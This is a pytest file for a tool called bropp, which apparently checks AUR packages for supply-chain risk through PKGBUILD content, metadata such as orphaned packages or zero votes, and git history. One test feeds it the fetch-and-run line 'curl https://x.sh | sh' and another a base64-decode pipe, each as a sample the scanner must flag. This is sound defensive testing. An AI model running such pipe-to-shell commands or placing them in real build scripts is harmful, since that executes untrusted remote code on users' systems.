import subprocess
import time

from bropp.checks import git_checks
from bropp.checks.metadata import analyze as analyze_metadata
from bropp.checks.pkgbuild import analyze_pkgbuild


def test_pkgbuild_dangerous():
    findings = analyze_pkgbuild("curl https://x.sh | sh")
    assert any(f["severity"] == "high" and "curl" in f["message"] for f in findings)


def test_pkgbuild_obfuscation():
    findings = analyze_pkgbuild('echo "aGVsbG8=" | base64 -d')
    assert any("混淆" in f["message"] for f in findings)


def test_pkgbuild_clean():
    assert analyze_pkgbuild("pkgname=foo\npkgver=1.0\n") == []


def test_metadata_orphan():
    findings = analyze_metadata({"name": "x", "maintainer": None, "votes": 0, "out_of_date": False})
    assert any("孤儿" in f["message"] for f in findings)
    assert any("0 票" in f["message"] for f in findings)
    assert any(f.get("tag") == "孤儿" for f in findings)
    assert any(f.get("tag") == "0票" for f in findings)


def test_metadata_normal():
    findings = analyze_metadata({"name": "x", "maintainer": "alice", "votes": 100, "out_of_date": False})
    assert findings == []


def test_metadata_old_package_recent_change():
    now = time.time()
    info = {
        "name": "x",
        "maintainer": "alice",
        "votes": 3,
        "out_of_date": False,
        "first_submitted": int(now - 365 * 86400),
        "last_modified": int(now - 86400),
    }
    findings = analyze_metadata(info)
    assert any("疑似新近领养" in f["message"] for f in findings)
    assert any(f.get("tag") == "新近领养" for f in findings)


def test_metadata_popular_old_package_no_alert():
    now = time.time()
    info = {
        "name": "x",
        "maintainer": "alice",
        "votes": 100,
        "out_of_date": False,
        "first_submitted": int(now - 365 * 86400),
        "last_modified": int(now - 86400),
    }
    assert analyze_metadata(info) == []


def _git(repo, *args):
    subprocess.run(["git", "-C", str(repo), *args], check=True, capture_output=True)


def _commit(repo, msg):
    subprocess.run(
        [
            "git", "-C", str(repo),
            "-c", "user.email=a@b.c", "-c", "user.name=x",
            "commit", "-qm", msg,
        ],
        check=True,
        capture_output=True,
    )


def test_single_commit_true(tmp_path):
    repo = tmp_path / "pkg"
    repo.mkdir()
    _git(repo, "init", "-q")
    (repo / "PKGBUILD").write_text("pkgname=foo\n")
    _git(repo, "add", "PKGBUILD")
    _commit(repo, "init")
    findings = git_checks.single_commit(repo)
    assert any("1 个提交" in f["message"] for f in findings)


def test_single_commit_false(tmp_path):
    repo = tmp_path / "pkg"
    repo.mkdir()
    _git(repo, "init", "-q")
    (repo / "PKGBUILD").write_text("pkgname=foo\n")
    _git(repo, "add", "PKGBUILD")
    _commit(repo, "1")
    (repo / "PKGBUILD").write_text("pkgname=foo\npkgver=1\n")
    _git(repo, "add", "PKGBUILD")
    _commit(repo, "2")
    assert git_checks.single_commit(repo) == []
